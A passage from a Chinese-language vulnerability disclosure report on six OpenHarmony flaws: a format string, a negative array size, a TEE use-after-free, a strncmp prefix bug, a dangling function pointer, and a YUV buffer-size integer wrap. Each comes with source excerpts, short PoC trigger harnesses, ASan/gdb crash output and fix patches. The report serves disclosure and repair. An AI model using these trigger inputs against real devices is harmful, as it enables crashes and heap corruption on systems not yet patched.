`dir_name` 的前段是调用方给的 `dir_path` 原文，末尾由 L86 追加 `"/%s"`，L96 整串作为 `snprintf` 的格式串使用，唯一可变参数是 `dirEntry->d_name`。于是 `dir_path` 中出现的 `%p` / `%s` / `%n` 都会被当作转换说明符解释（CWE-134）——攻击者数据进入了格式串而非参数列表。递归（L102）还会把 `snprintf` 产出的路径作为下一轮 `dir_path`：只要目录树里存在名字带 `%` 的子目录，它就会成为下一轮的格式串。

**数据流**：`HmcMaterialContent::DeleteDiskFile`（`sdk/src/Service/Material/Entity/HmcMaterialContent.cpp:441-451`）把 `contentId` 拼进 `realPicDir` / `downContentDir` 后传给 `HmcRemoveDirTree`（L445/L451）。**可达性前提**：`contentId` 或素材目录下的子目录名需含 `%`——该字符集在素材导入/下发链路上游，本轮未追到底，如实标注。

**运行结果（2026-12-16，等价 ASan）**：harness 直接编译 `HmcRemoveDirTree`（L78-114 逐字，gitcode 7.0 == master 同一文件）并传入含格式符的目录名：

```
trigger d_%p : [LOGW] Failed to delete file /tmp/wt_photos_fmt_671/d_0x52d000000443/, errno 2.  rc=-1
trigger d_%s : [LOGW] Failed to delete file /tmp/wt_photos_fmt_671/d_sub/, errno 2.          rc=-1
trigger d_%n : [LOGW] Failed to delete file /tmp/wt_photos_fmt_671/d_/, errno 2.             rc=-1
control      : rc=0, dir_still_exists=0（plain_dir 被递归删除）
```

`d_%p` 被展开为 `0x52d000000443`（`d_name` 的 ASan 堆地址）——证明 `%` 确实被当成格式说明符；`d_%n` 的 `%n` 被处理并消耗参数（路径变成 `d_/`）。

### 3. 影响分析

- **影响模块**：`applications/standard/photos` 的图片编辑器 SDK（`HmcDir`）。
- **影响功能**：素材删除链路 `HmcMaterialContent::DeleteDiskFile` → `HmcRemoveDirTree`。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v7.0、master 在位（gitcode；gitee master 停在 6.0 快照）；v4.1 / v5.0 / v5.1 / v6.0 无 `imageEditor` 目录 → 未引入。
- **严重程度**：Medium（4.4）。`%s` 类可致越界读/崩溃与路径异常，`%n` 具备内存写条件；可达性受“路径含 `%`”这一前提限制。

### 4. 修复建议

不要构造格式串，直接把两段拼起来（并删除 85-86 的 `dir_name` 缓冲/`strncat`）：

```cpp
snprintf(absolutePath, sizeof(absolutePath), "%s/%s",
         dir_path.c_str(), dirEntry->d_name);
```

补丁见 `cases/photos_imageeditor_format_string/patch.diff`（镜像 `patches/photos_imageeditor_format_string.patch`）。

---

## avsession-cj-array-negsize

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/av_session（CJ FFI 桥接层） |
| 源码文件 | frameworks/cj/src/cj_avsession_utils.cpp |
| 关键行号 | `InnerSetWantParamsArrayInt` 166-181（`std::vector` 构造 169）；`SetDataParameters` 234-275；`convertCJStructToNative(CArray)` 1062-1068 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-1284（数量输入校验不当） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | CParameters.size 按 int64 由调用方给出，负值进 `std::vector` 区间构造抛 `std::length_error`，FFI 无 try/catch → 进程 abort |

```cpp
/* cj_avsession_utils.cpp:166-169 */
bool InnerSetWantParamsArrayInt(CParameters* head, WantParams &wantParams)
{
    int *intArr = static_cast<int *>(head->value);
    std::vector<int> intVec(intArr, intArr + head->size);   // 169：head->size 负值 → 区间反向
    ...
}

/* 调用链上的唯一"校验"：只看外层 CArray.size */
int32_t convertCJStructToNative(const CArray& cj, AAFwk::WantParams &native)   // 1062
{
    if (cj.size > 0) { return SetDataParameters(cj, native); }
    return CJNO_ERROR;
}
```

### 2. 漏洞详细描述

`CArray` 为 `{void* head; uint64_t size;}`，数组元素是 `CParameters{valueType, key, value, int64_t size}`（`cj_avsession_prototypes.h:28-43`）。入口 `convertCJStructToNative` 只判外层 `cj.size > 0`；`SetDataParameters` 再按 `head->valueType` 分发，`I32_PTR_TYPE` 走到 `InnerSetWantParamsArrayInt`，第 169 行直接用 `head->size` 作为 `std::vector<int>` 的区间长度——`head->size` 全程没有 `>= 0` 或上界校验。

负值使 `intArr + head->size` 落到数组之前（迭代器区间反向），libstdc++ 的区间构造按极大长度计算并抛出 `std::length_error`（`cannot create std::vector larger than max_size()`）。FFI 导出函数没有 try/catch，异常越过 C 边界后 `std::terminate` → `SIGABRT`。`InnerSetWantParamsArrayBool` / `Double` / `FD` 同样以 `head->size` 构造容器，缺同一校验。

**可达链**：`FfiMultimediaAVSessionDispatchSessionEvent`（`cj_avsession_ffi.cpp:114`）→ `CJAVSessionImpl::DispatchSessionEvent`（`cj_avsession_impl.cpp:233-236`）→ `convertCJStructToNative(args, paras)` → `SetDataParameters` → I32_PTR_TYPE 分支 → `InnerSetWantParamsArrayInt`；另一入口 `FfiMultimediaAVSessionSetExtras`（`cj_avsession_ffi.cpp:60`）→ `SetExtras` 走同一转换路径。

### 3. PoC 源代码

```cpp
/* 等价 ASan harness：InnerSetWantParamsArrayInt（L166-181）逐字取自 OH 上游 */
int values[4] = {1, 2, 3, 4};
CParameters head = { .valueType = I32_PTR_TYPE, .key = "k", .value = values, .size = -1 };
InnerSetWantParamsArrayInt(&head, wp);   // L169 → std::vector<int>(values, values - 1)
```

完整驱动见 `cases/avsession_cj_array_negsize/poc.c`，脚本见 `tools/harness/repro/avsession_negsize/build.sh`。

**运行结果（2026-12-16，等价 ASan）**：

```
trigger: [run] InnerSetWantParamsArrayInt(key=k, valueType=8, size=-1)
         terminate called after throwing an instance of 'std::length_error'
         what():  cannot create std::vector larger than max_size()
         Aborted (core dumped)                                  -> trigger_exit=134
control: size=3 -> returned 1                                    -> control_exit=0
```

函数体与 `cj_avsession_utils.cpp` L166-181 逐行一致（gitee master == v6.0 == v7.0）；`CParameters` 布局照 `cj_avsession_prototypes.h`；`AAFwk::*` 为测试替身。**层级为「等价 ASan」**，未在真机运行。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/av_session` 的 CJ FFI 桥接层。
- **影响功能**：`FfiMultimediaAVSessionDispatchSessionEvent` / `FfiMultimediaAVSessionSetExtras` 的 WantParams 转换。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v5.1（`SetDataParameters` 内联同形）、v6.0、v7.0、master 在位；v4.1、v5.0 无 `frameworks/cj` 目录 → 未引入。
- **严重程度**：Medium（5.5）。调用方进程 abort，属拒绝服务，不涉及内存破坏或提权。

### 5. 修复建议

在 `SetDataParameters` 循环内（或各数组辅助函数入口）校验 `head->size`：

```cpp
auto key = std::string(head->key);
if (head->size < 0) {
    SLOGE("CParameters size is negative!");
    return AVSESSION_ERROR;
}
```

补丁见 `cases/avsession_cj_array_negsize/patch.diff`（镜像 `patches/avsession_cj_array_negsize.patch`）。

---

## tee-os-kernel-procmgr-unlock-after-free

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/tee/tee_os_kernel（TEE OS 内核，ChCore 派生） |
| 源码文件 | user/system-services/system-servers/procmgr/procmgr.c |
| 关键行号 | `handle_wait` 第 180-244 行；释放第 233 行、解锁第 235 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416（释放后使用） |
| 严重程度 | High（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` = 7.1） |
| 评级依据 | `free(child)` 后对同块内嵌的 `wait_lock` 执行 `pthread_mutex_unlock`（读写 mutex 字）；wait() 的正常返回路径必达 |

```c
pthread_mutex_lock(&child->wait_lock);                 // 213
if (READ_ONCE(child->state) == PROC_STATE_EXIT) {
    ...
    pthread_mutex_lock(&recycle_lock);                 // 230
    list_del(&child->node);
    free_proc_node_resource(child);
    free(child);                                       // 233 整块释放
    pthread_mutex_unlock(&recycle_lock);               // 234
    pthread_mutex_unlock(&child->wait_lock);           // 235 对已释放块内的 mutex 解锁
    pthread_mutex_unlock(&client_proc->lock);
    ipc_return(ipc_msg, ret_pid);
}
```

### 2. 漏洞详细描述

`handle_wait` 是 procmgr 对 `PROC_REQ_WAIT`（wait/waitpid）的服务端实现（分发在 `procmgr.c:343-344`）。`child` 是 `struct proc_node *`，`wait_lock` 是**内嵌**在该结构体内的 `pthread_mutex_t`。当被等待的子进程已经退出（`PROC_STATE_EXIT`——这正是 wait 的常规返回条件），L233 把整块 `free(child)` 归还分配器，L235 又在同一地址 `pthread_mutex_unlock(&child->wait_lock)`。

`pthread_mutex_unlock` 不是只读：它要写 mutex 的 owner/state 字段并在需要时 futex 唤醒。也就是说这是**对已释放堆内存的写**。同函数 else 分支（L238-241）只在未释放时解锁，对比可见 233/235 顺序写反。

**触发条件**：任意 TEE 进程对已退出的子进程调用 wait() → 无需错误注入、无需竞态。

### 3. PoC 源代码

```c
/* 等价 ASan harness：handle_wait 逐字取自 procmgr.c L180-244 */
child->state = PROC_STATE_EXIT;   /* 子进程已退出 */
list_add(&child->node, &client->children);
handle_wait(NULL, 1, &pr);        /* L233 free(child) → L235 unlock(&child->wait_lock) */
```

完整驱动见 `cases/tee_os_kernel_procmgr_unlock_after_free/poc.c`，脚本见 `tools/harness/repro/tee_procmgr_wait/build.sh`。

**运行结果（2026-12-16，等价 ASan）**：

```
trigger: ASan heap-use-after-free on 0x5110000001a8
         READ of size 4；240 字节堆块内偏移 40 = wait_lock 字段（harness 结构布局）
         #0 wt_pthread_mutex_unlock shim.h:164
         #1 handle_wait extracted.inc:57（= procmgr.c:235）
         freed by handle_wait extracted.inc:55（= procmgr.c:233 free(child)）  -> trigger_exit=1
control: pid=4242 不在子进程链表 → ipc_return(-3)                            -> control_exit=0
```

另有一条既有复现（2026-12-10 两轮，2026-12-16 复跑仍 SIGSEGV）：`tools/harness/repro/tee_procmgr/` 用受保护堆（`free` 时 `mprotect(PROT_NONE)`、地址永不回收），触发路径同为 handle_wait 的 EXIT 分支。gdb 帧：`#0 ___pthread_mutex_unlock (mutex=0x7ffff7fb9048)` ← `#1 run_fragment handle_wait_frag.inc:23`（= procmgr.c:235），互斥量地址落在被撤销的 `0x7ffff7fb9000` 块内（偏移 0x48）。证据见 `tools/harness/repro/tee_procmgr/evidence_{run,gdb}.txt`。

**层级为「等价 ASan」**：`handle_wait` 逐字取自 TEE OS master `f4ef1db`（与上游一致），`list_head`/`proc_node`/`proc_request` 按源定义复制；pthread 用 glibc、分配器用 malloc/free 替身。**说明**：ASan 不检测 libc 内部（实测 free 后直接调真实 `pthread_mutex_unlock` 不产生报告），因此解锁经探测替身：先对同一 mutex 字做一次 instrumented 读，再调用真实 unlock——这正是真实 unlock 会做的访问。未在 TEE/QEMU 上运行。

### 4. 影响分析

- **影响模块**：`base/tee/tee_os_kernel` 的 `procmgr`（TEE 内进程管理服务）。
- **影响功能**：`wait()`/`waitpid()`（`PROC_REQ_WAIT`）服务端；子进程退出即命中。
- **影响版本**：v6.0 / v7.0 / master 在位；v4.1 / v5.0 / v5.1 发布清单（`ohos/ohos.xml`）无 `tee_os_kernel` 条目 → 未引入。
- **严重程度**：High（7.1）。对已释放堆的写（mutex 字），procmgr 属多线程服务，被回收块若被复用则破坏其它对象堆内容；TEE 侧进程管理失效。未证明代码执行，故 C:N。

### 5. 修复建议

```c
pthread_mutex_lock(&recycle_lock);
list_del(&child->node);
free_proc_node_resource(child);
pthread_mutex_unlock(&recycle_lock);
pthread_mutex_unlock(&child->wait_lock);
free(child);                          /* 移到 unlock 之后 */
pthread_mutex_unlock(&client_proc->lock);
ipc_return(ipc_msg, ret_pid);
```

补丁见 `cases/tee_os_kernel_procmgr_unlock_after_free/patch.diff`（镜像 `patches/tee_os_kernel_procmgr_unlock_after_free.patch`）。

---

## dsoftbus-compress-flag-prefix-cmp

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/dsoftbus（设备认证） |
| 源码文件 | core/authentication/src/auth_session_json.c |
| 关键行号 | `SetCompressFlag` 第 2380-2398 行；比较语句第 2387 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-697（比较判定错误） |
| 严重程度 | Low（CVSS 3.1 `AV:A/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N` = 3.5） |
| 评级依据 | 逻辑缺陷：strncmp 长度取自对端字符串，前缀/空串即置位压缩标志；无内存破坏 |

```c
static void SetCompressFlag(const char *compressCapa, bool *sessionSupportFlag)
{
    ...
    bool isRemoteSupportCompress = false;
    if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) == 0) {   // 2387
        isRemoteSupportCompress = true;
    } else {
        isRemoteSupportCompress = false;
    }
    if (IsFeatureSupport(node->feature, BIT_INFO_COMPRESS) && isRemoteSupportCompress) {
        *sessionSupportFlag = true;
        ...
    } else {
        *sessionSupportFlag = false;
    }
}
```

### 2. 漏洞详细描述

`strncmp` 的第三个参数取了第一个参数 `compressCapa`（对端 JSON 字段 `supportInfoCompress`）的长度，而非常量 `"true"` 的长度。`strncmp` 只比较前 n 个字节，于是：

| 对端 `supportInfoCompress` | strlen | 比较结果 | isRemoteSupportCompress |
|---|---|---|---|
| `"true"` | 4 | 相等 | true（预期） |
| `"t"` | 1 | 相等 | **true（不应）** |
| `"tr"` | 2 | 相等 | **true（不应）** |
| `"tru"` | 3 | 相等 | **true（不应）** |
| `""`（空串） | 0 | n=0 恒相等 | **true（不应）** |
| `"false"` | 5 | 不等 | false |

同文件 L717 的同类判断用的是常量长度 `strncmp((char *)data, TRUE_STRING_TAG, strlen(TRUE_STRING_TAG))`——两处本意相同（是否等于 `"true"`），一处取常量长度、一处取变量长度，可证 2387 行是笔误。

**可达性**：对端设备信息 JSON 的 `supportInfoCompress` 经 `OptString`（`auth_session_json.c:2561`）读入 `compressParse`，L2562 调用 `SetCompressFlag`；`L2559` 的分支条件是连接类型不是 WIFI / USB / SESSION_KEY。置位后 `SetCompressFlagByAuthInfo`（`auth_session_message.c:199-213`）对 deviceInfo 消息执行 `DataCompress`。

**影响边界（如实）**：压缩发生在加密之前，但被压缩内容由本地生成、攻击者无法放入选择明文，不构成 CRIME；若对端并不支持压缩则解不开，认证流程失败。本条按**逻辑缺陷**计 Low，不主张可利用的内存安全影响。

### 3. PoC 源代码

```c
/* 等价 harness：SetCompressFlag 逐字取自 auth_session_json.c:2380-2398 */
g_localNode.feature = (1ULL << BIT_INFO_COMPRESS);   /* 本地支持压缩 */
SetCompressFlag("t",  &flag);   /* flag=1，应为 0 */
SetCompressFlag("",   &flag);   /* flag=1，应为 0 */
```

完整驱动见 `cases/dsoftbus_compress_flag_prefix_cmp/poc.c`，脚本 `tools/harness/repro/dsoftbus_compress_cmp/build.sh`。

**运行结果（2026-12-16，等价 harness）**：

```
trigger: input="t"   actual_support=1 expected=0  MISMATCH
         input="tr"  actual_support=1 expected=0  MISMATCH
         input="tru" actual_support=1 expected=0  MISMATCH
         input=""    actual_support=1 expected=0  MISMATCH
         input="true"  actual_support=1 expected=1  ok
         input="false" actual_support=0 expected=0  ok
         mismatches=4  -> trigger_exit=1
control: mismatches=0  -> control_exit=0
```

**层级为「等价（函数级）」**：`SetCompressFlag` 逐字取自 gitcode master（与本地检出逐字一致），`IsFeatureSupport` 按上游 `lnn_feature_capability.c:45-48` 原样，`NodeInfo`/`LnnGetLocalNodeInfo` 为桩。逻辑缺陷无内存破坏，输出表本身即证据。

### 4. 影响分析

- **影响模块**：`foundation/communication/dsoftbus` 设备认证（`auth_session_json` / `auth_session_message`）。
- **影响功能**：对端能力协商（`supportInfoCompress`）→ `isSupportCompress` → 认证消息是否压缩。
- **影响版本**：v4.1 / v5.0 / v5.1 / v6.0 / v7.0 / master 六分支全部在位（v4.1 的实现在 `auth_session_message.c:627`，5.0 起迁至 `auth_session_json.c`）。
- **严重程度**：Low（3.5）。协议能力标记与对端声明不一致，可能使认证失败；无越权/内存破坏证据。

### 5. 修复建议

```c
if (strcmp(compressCapa, TRUE_STRING_TAG) == 0) {
    isRemoteSupportCompress = true;
}
/* 或与 L717 一致： */
if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(TRUE_STRING_TAG)) == 0) {
```

补丁见 `cases/dsoftbus_compress_flag_prefix_cmp/patch.diff`（镜像 `patches/dsoftbus_compress_flag_prefix_cmp.patch`）。

---

## usb-ddk-permission-dangling-fnptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/usb（USB Device DDK 服务） |
| 源码文件 | usb/ddk_service/common/src/usb_ddk_permission.cpp |
| 关键行号 | `InitVerifyAccessToken` 第 36-66 行（L56 赋值、L58-64 失败分支）；`VerifyPermission` 第 87 行调用 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-672（资源释放后使用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:L/A:H` = 5.3） |
| 评级依据 | `dlsym("GetApiVersion")` 失败分支 dlclose 后未复位已赋值的 `g_verifyAccessToken`；VerifyPermission 判空放行后调用悬垂函数指针；触发需 wrapper 库与服务版本错配（AC:H） |

```c
    g_verifyAccessToken = reinterpret_cast<VerifyAccessTokenFunc>(funcPtr);   // 56
    void *getApiVersionPtr = dlsym(g_libHandle, "GetApiVersion");             // 58
    if (getApiVersionPtr == nullptr) {
        HDF_LOGE(...);
        dlclose(g_libHandle);              // 61 库已卸载
        g_libHandle = nullptr;
        return;                            // 63 g_verifyAccessToken 未复位
    }
    ...
    if (g_verifyAccessToken == nullptr) { return false; }        // 82 非空放行
    uint32_t callerToken = IPCSkeleton::GetCallingTokenID();
    int result = g_verifyAccessToken(callerToken, permissionName);   // 87 调用已卸载代码段
```

### 2. 漏洞详细描述

`InitVerifyAccessToken` 依次 dlsym 两个符号：先 `VerifyAccessToken`（成功即赋给 `g_verifyAccessToken`，L56），再 `GetApiVersion`（L58）。后者失败时 L61-63 依次 `dlclose(g_libHandle)`、`g_libHandle = nullptr`、`return`——**唯独没有复位 `g_verifyAccessToken`**；而 `Reset()`（L68-76）里明明白白有这一句（L71），可见「句柄为空则指针为空」是作者本意的不变量。

返回 `VerifyPermission` 后，L82 的 `if (g_verifyAccessToken == nullptr) return false;` 因指针非空而放行，L87 调用的是已被 `dlclose` 卸载的库中的地址。

**版本差异**：v5.1 / v6.0 的早退条件写作 `g_verifyAccessToken != nullptr && g_verifyAccessToken != nullptr`（同指针写两遍的笔误），v7.0 改成 `&& g_getApiVersion != nullptr`——但两者失败分支都没有复位，每次调用都会重新 dlopen/dlclose 并带着悬垂指针返回，缺陷仍在；gitcode master 在失败分支补了 `g_verifyAccessToken = nullptr;` 才是真修复。

**前置条件（如实说明）**：正常同版本构建里 wrapper 同时导出两个符号（`libusb_ddk_dynamic_library_wrapper.map`：`VerifyAccessToken` + `GetApiVersion`），不触发；需要 wrapper 库与服务版本错配（wrapper 较老、不导出 `GetApiVersion`）。故本条按稳健性/安全性缺陷（CWE-672）计 Medium 5.3，不主张任意攻击者可直接触发。触发后落入已卸载代码段 → USB DDK 服务进程崩溃；若地址被后续 dlopen 复用，调用目标不再受控（故 I:L）。

### 3. PoC 源代码

```c
/* 等价 harness：usb_ddk_permission.cpp L27-102 逐字（gitcode 7.0 141a70d8）*/
/* 假 wrapper 库 lib_trigger 只导出 VerifyAccessToken；lib_control 两符号都有 */
bool ok = DdkPermissionManager::VerifyPermission("ohos.permission.USB_MANAGE");
```

完整驱动见 `cases/usb_ddk_permission_dangling_fnptr/poc.c`（C++ 源），脚本 `tools/harness/repro/usbddk_dangling/build.sh`。

**运行结果（2026-12-16，等价 harness，真实 dlopen/dlclose）**：

```
trigger: [run] DdkPermissionManager::VerifyPermission("ohos.permission.USB_MANAGE")
         Segmentation fault (core dumped)    -> trigger_exit=139
         gdb: #0 0x00007ffff7fb70f9 in ?? ()     （已卸载库地址）
              #1 OHOS::HDI::Usb::Ddk::DdkPermissionManager::VerifyPermission
                 at extracted.inc:62（= 源 L87）
control: [run] returned 1   -> control_exit=0
```

**层级为「等价 harness」**：四个函数逐字取自 v7.0 文件（L27-102，diff 0 行），`dlopen/dlclose` 为真实 glibc 调用，wrapper 为测试替身（按测例只导出/双导出符号），HDF 日志与 `IPCSkeleton` 为桩。未在设备/服务进程上运行。

### 4. 影响分析

- **影响模块**：`drivers/peripheral/usb` 的 USB Device DDK 服务（`usb_ddk_service_common`）。
- **影响功能**：`DdkPermissionManager::VerifyPermission`（usb_service / scsi_service 等调用点）；`GetHapApiVersion` 因 `g_getApiVersion` 为空会安全失败。
- **影响版本**：v5.1 / v6.0 / v7.0 在位；gitcode master（d2c6600）已修复；v4.1 / v5.0 的 `usb/ddk_service/common` 为空目录、文件未引入 → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.3）。对已卸载代码段的间接调用（SIGSEGV）或地址复用后的失控调用；需版本错配。

### 5. 修复建议

```c
    if (getApiVersionPtr == nullptr) {
        HDF_LOGE("%{public}s dlsym getApiVersionPtr failed: %{public}s", __func__, dlerror());
        dlclose(g_libHandle);
        g_libHandle = nullptr;
        g_verifyAccessToken = nullptr;      /* 补上这一句 */
        return;
    }
```

恢复不变量「`g_libHandle == nullptr` 时两个函数指针都为 `nullptr`」。补丁基线为 v7.0 文件；见 `cases/usb_ddk_permission_dangling_fnptr/patch.diff`（镜像 `patches/usb_ddk_permission_dangling_fnptr.patch`）。

## image-framework-p010-budget-wrap

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（图像格式转换库） |
| 源码文件 | frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp |
| 关键行号 | `YuvP010ToYuv` 第 753-803 行（L770-771 预算、L777 分配、L782 调用）；`NV12P010ToNV21P010SoftDecode` 第 159-174 行；`YuvP010ToRGB10` 第 301-340 行（同形） |
| CVE 编号 | （新发现；快照缺失的上游安全加固） |
| CWE 分类 | CWE-190（整数溢出）→ CWE-787（越界写） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:L/A:H` = 5.3） |
| 评级依据 | 中间缓冲大小按 `(size_t(uvOffset) + size_t(uvStride)*uvHeight)*2` 计算，32 位元数据字段的乘积在 size_t 内回绕为 2 字节，`new[]` 后 swap helper 按 `uvOffset` 写 `uint16_t` 越界；触发需特定 YUVDataInfo 几何（AC:H） |

```cpp
    if (srcParam.format == PixelFormat::YCRCB_P010) {
        size_t midBufferSize = (static_cast<size_t>(yDInfo.uvOffset) +      // 770
            static_cast<size_t>(yDInfo.uvStride) * yDInfo.uvHeight) * TWO_SLICES;  // 771
        if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) { // 772
            ...
        }
        midBuffer = new(std::nothrow) uint8_t[midBufferSize]();             // 777
        ...
        NV12P010ToNV21P010SoftDecode(srcParam.slice[0], yDInfo, midBuffer); // 782
```
```cpp
    uint32_t size_uv = yDInfo.uvOffset / TWO_SLICES;                        // 165
    for (uint32_t i = 0; i < yDInfo.uvOffset; i++) {                        // 166
        dst[i] = src[i];                                                    // 167  uint16_t 写
    }
```

### 2. 漏洞详细描述

`YuvP010ToYuv` 处理 `YCRCB_P010 → NV12` 时，先把源平面做 NV12/NV21 交换到一块临时堆缓冲：大小按 `L770-771` 用 `uvOffset + uvStride * uvHeight`（再乘 2）计算。`uvStride / uvHeight / uvOffset` 都是 `YUVDataInfo` 的 uint32 字段（来自 `PixelMap::GetImageYUVInfo`，可由解码插件的 `PlImageInfo` 或 `SetImageYUVInfo` 填入）。在 64 位 size_t 下取上游回归用例的几何：`uvStride=0x80000001`、`uvHeight=0xFFFFFFFE`、`uvOffset=3`：

- `3 + (2^31+1)(2^32-2) = 2^63 + 1`；再乘 `TWO_SLICES=2` 得 `2^64 + 2`，按无符号回绕为 **2**；
- `midBufferSize=2` 通过了 L772 的 `==0` 与 `> 600MB` 检查；
- L777 分配 2 字节堆块后，L782 调用 `NV12P010ToNV21P010SoftDecode`：L166-168 第一循环按 `uvOffset=3` 以 `uint16_t` 写 `dst[0..2]`（6 字节），在 `i=1`（偏移 2..3）就越过 2 字节堆块；L169-172 第二循环还会用 `dst_vu = dst + uvOffset` 再写更远。

`YuvP010ToRGB10`（L301-340）在 `YCRCB_P010` 分支使用同一预算表达式（L318-319）与同一 helper 调用（L330），缺陷相同。

**前置条件（如实说明）**：需要 `YUVDataInfo` 给出极端平面几何（正常解码的 stride/height 由宽高算出，罕见此组合）；本机未追到跨进程或文件解析端到端入口，也不主张任意攻击者可直接触发。按 CWE-190→CWE-787 的 API/元数据信任边界缺陷计 Medium 5.3：触发后为确定的堆越界写（ASan 实测），可致调用进程崩溃或堆破坏。

**与上游时间线**：本地检出快照为 2026-12-10 01:22；上游 image_framework 在 2026-12-10 18:38（abcf51c4，增加 `CheckP010IntermediateBudget`）与 19:11（dbbfec05，把预算比较改为 uint64 样本数防回绕）合入修复，gitcode master 08b939bc 已含完整守卫。本地检出因此仍是修复前代码。

### 3. PoC 源代码

```c
/* 等价 harness：image_format_convert_utils.cpp L159-174 / L724-751 / L753-803 逐字 */
YUVDataInfo info; info.yWidth=2; info.yHeight=2; info.yStride=2; info.uvWidth=1;
info.uvStride = (UINT32_MAX / 2) + 2;   /* 0x80000001 */
info.uvHeight = UINT32_MAX - 1;         /* 0xFFFFFFFE */
info.uvOffset = 3;
YuvP010ToYuv(src, info, PixelFormat::YCRCB_P010, dest /*NV12*/, PixelFormat::NV12);
```

完整驱动见 `cases/image_framework_p010_budget_wrap/poc.c`（C++ 源）；脚本 `tools/harness/repro/image_p010/build.sh`。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [run] trigger uvStride=0x80000001 uvHeight=0xFFFFFFFE uvOffset=3 -> midBufferSize=2
         ==644==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x502000000012
         WRITE of size 2 at 0x502000000012 thread T0
           #0 NV12P010ToNV21P010SoftDecode extracted.inc:17（= 源 L167）
           #1 YuvP010ToYuv extracted.inc:84（= 源 L782）
         0x502000000012 is located 0 bytes after 2-byte region [0x502000000010,0x502000000012)
         trigger_exit=1
control: [run] control uvStride=0x00000002 uvHeight=0x00000001 uvOffset=4 -> midBufferSize=12
         [run] YuvP010ToYuv returned true
         control_exit=0
```

**等价 harness（保留作逐字节对照）**：三个函数逐字取自本地修复前文件；shim 仅提供 `YUVDataInfo`/`DestConvertInfo` 等类型与常量，`SoftDecode`（ffmpeg/libyuv 后端）为桩（触发路径在到达它之前即越界，对照路径返回 true）。

**真库复验（2026-12-16，真库 libimage_native.z.so）**：直接 dlopen 树内 x86_64_virt 产出的 `libimage_native.z.so`，调用其导出符号 `OHOS::Media::ImageFormatConvertUtils::NV21P010ToNV12@@1.0`（客户端 `poc_real.c`，脚本 `tools/harness/repro/image_p010_real/run.sh`）：

```
trigger: [run] trigger real libimage_native NV21P010ToNV12 uvStride=0x80000001 uvHeight=0xFFFFFFFE uvOffset=3 -> budget=2
         SIGSEGV（run_exit=139）；gdb #0 __libc_free+150，栈返回地址落 libimage_native.z.so file offset 0xbcb59
         llvm-addr2line(lib.unstripped)：OHOS::Media::YuvP010ToYuv（image_format_convert_utils.cpp）
control: [run] control ... uvStride=0x00000002 uvHeight=0x00000001 uvOffset=4 -> budget=12
         [run] NV21P010ToNV12 returned true，control_exit=0
```

即同一几何下真库分配 2 字节 `midBuffer`，交换循环写坏堆后由 `delete[]` 触发 `__libc_free` 崩溃；ASan 等价 harness 精确指出越界写为 `WRITE of size 2`。证据：`tools/harness/repro/image_p010_real/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的格式转换库（`libimage_native` 等）。
- **影响功能**：`ImageFormatConvertUtils::NV21P010ToNV12 / NV21P010ToNV21 / NV21P010ToRGB*` 等 YCRCB_P010 输出转换；调用入口 `ImageFormatConvert::YUVConvertImageFormatOption`（从 PixelMap 取 `GetImageYUVInfo` 后调度到该函数）。
- **影响版本**：v5.0 / v5.1 / v6.0 / v7.0 均含无预算守卫的回绕表达式（v5.0/5.1 为 `(uvOffset + uvWidth*uvWidth*2)*2`，v6.0 为 `(uvOffset + uvWidth*uvHeight*2)*2`，v7.0 为 `(uvOffset + uvStride*uvHeight)*2`，均为 uint32 乘法）；v4.1 的 converter 目录无 `image_format_convert_utils.cpp`，未引入；gitcode master（08b939bc）已修复。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.3）。确定的堆越界写（2 字节块上写 6+ 字节，且第二循环继续外写）；利用前提为极端 `YUVDataInfo` 几何。

### 5. 修复建议

按上游 abcf51c4 / dbbfec05 的最终形态（master 08b939bc）：

```cpp
static bool CheckP010IntermediateBudget(const YUVDataInfo &yDInfo)
{
    bool cond = ImageUtils::CheckMulOverflow<uint32_t>(yDInfo.yWidth, yDInfo.yHeight, STRIDES_PER_PLANE);
    if (cond) { return false; }
    size_t nestedSize = static_cast<size_t>(yDInfo.yWidth) * yDInfo.yHeight * STRIDES_PER_PLANE;
    uint64_t outerSamples = static_cast<uint64_t>(yDInfo.uvOffset) +
        static_cast<uint64_t>(yDInfo.uvStride) * yDInfo.uvHeight;
    bool tooLarge = outerSamples > PIXEL_MAP_MAX_RAM_SIZE / TWO_SLICES || nestedSize > PIXEL_MAP_MAX_RAM_SIZE ||
        outerSamples > (PIXEL_MAP_MAX_RAM_SIZE - nestedSize) / TWO_SLICES;
    return !tooLarge;
}
```

